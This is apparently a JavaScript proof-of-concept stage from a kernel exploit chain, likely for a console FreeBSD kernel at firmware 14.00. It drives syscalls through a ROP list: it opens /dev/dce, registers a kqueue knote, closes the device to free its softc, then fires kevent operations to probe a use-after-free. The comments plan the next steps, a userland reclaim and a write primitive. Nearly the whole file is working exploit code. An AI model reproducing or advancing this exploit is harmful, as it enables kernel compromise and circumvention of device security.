// F7 ISOLATION via ROP (native_call-in-poc_main is dead here: its stack capture deterministically finds
// 0x74, not code). Robust poc_run call-list, same as findkn/stage3. Question: is Stage-3's post-close
// EV_DELETE=-1 caused by close itself (knote removed/unusable) or by the reclaim step? This inserts
// close(dce) with NO reclaim and NO forged content between EV_ADD and the fire, then probes BOTH EV_ENABLE
// and EV_DELETE on the same ident:
//   - EV_ENABLE/EV_DELETE still 0 (as in the no-close findkn control) => knote SURVIVES close; the Stage-3
//     -1 was the RECLAIM, and the deterministic fire path is alive (next: add userland-arming reclaim).
//   - EV_ENABLE/EV_DELETE == -1 => close alone makes the ident unusable (knote gone from kq_knhash or in a
//     bad state); deterministic fire dead on 14.00 => plant-race or bank F7.
// Fires the kq op on the freed softc+0x30 once per op; in the brief window the 0x98 slot almost certainly
// still holds the knlist_init mtx (CFI-valid => benign), low panic risk. Does NOT reopen /dev/dce. Lint: ./lint.sh.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

const SYS_OPEN = 0x5, SYS_CLOSE = 0x6, SYS_KQUEUE = 0x16a, SYS_KEVENT = 0x16b;
const DCE_FILTER = 0xfff3, EV_ADD = 0x0001, EV_DELETE = 0x0002, EV_ENABLE = 0x0004, SEL = 6;

let st = null;

function poc_run() {
  const path = malloc(16); const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  const IDENT = (BigInt(SEL) << 48n) | 1n;
  const mk = (flags) => { const k = malloc(0x20); for (let i = 0; i < 0x20; i += 8) write64(k + i, 0n); write64(k + 0x00, IDENT); write16(k + 0x08, DCE_FILTER); write16(k + 0x0a, flags); return k; };
  const kadd = mk(EV_ADD), kena = mk(EV_ENABLE), kdel = mk(EV_DELETE);

  const seq = [];
  const re = (c) => { seq.push(c); return seq.length; };

  const op = poc_syscall(SYS_OPEN, [path, O_RDWR, 0]);
  const kq = poc_syscall(SYS_KQUEUE, []);
  const add = poc_syscall(SYS_KEVENT, [0, kadd, 1, 0, 0, 0]);
  const clo = poc_syscall(SYS_CLOSE, [0]);
  const ena = poc_syscall(SYS_KEVENT, [0, kena, 1, 0, 0, 0]);
  const del = poc_syscall(SYS_KEVENT, [0, kdel, 1, 0, 0, 0]);
  op.forward = [{ to: clo, arg: 0 }];
  kq.forward = [{ to: add, arg: 0 }, { to: ena, arg: 0 }, { to: del, arg: 0 }];

  const s_op = re(op); const s_kq = re(kq); const s_add = re(add);
  re(clo);                                   // close(dce) -> free O (NO reclaim after)
  const s_ena = re(ena); const s_del = re(del);
  st = { op: s_op, kq: s_kq, add: s_add, ena: s_ena, del: s_del };
  return seq;
}

function poc_main() {
  if (!st) { beacon('F7ISO', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const add = slot(st.add), ena = slot(st.ena), del = slot(st.del);
  beacon('F7ISO', `open=${slot(st.op)} kq=${slot(st.kq)} EV_ADD=${add} | close then: EV_ENABLE=${ena} EV_DELETE=${del} (NO reclaim)`);
  flush_beacons();
  let v;
  if (add !== 0) v = `EV_ADD failed (${add}) — attach broke this run; re-run.`;
  else if (ena === 0 || del === 0) v = `knote SURVIVES close (EV_ENABLE=${ena}/EV_DELETE=${del}, one returned 0 firing on freed-softc residual). So Stage-3's post-close -1 was the RECLAIM step, NOT close. Deterministic fire path is ALIVE — next: userland-arming reclaim between close and the fire, then prove the write.`;
  else v = `close alone makes the ident unusable (EV_ENABLE=${ena}, EV_DELETE=${del}, both -1 with no reclaim). The knote is gone from kq_knhash / unusable after close on 14.00 — deterministic fire is dead; go plant-race or bank F7.`;
  beacon('F7ISO', `VERDICT ${v}`);
  flush_beacons();
}
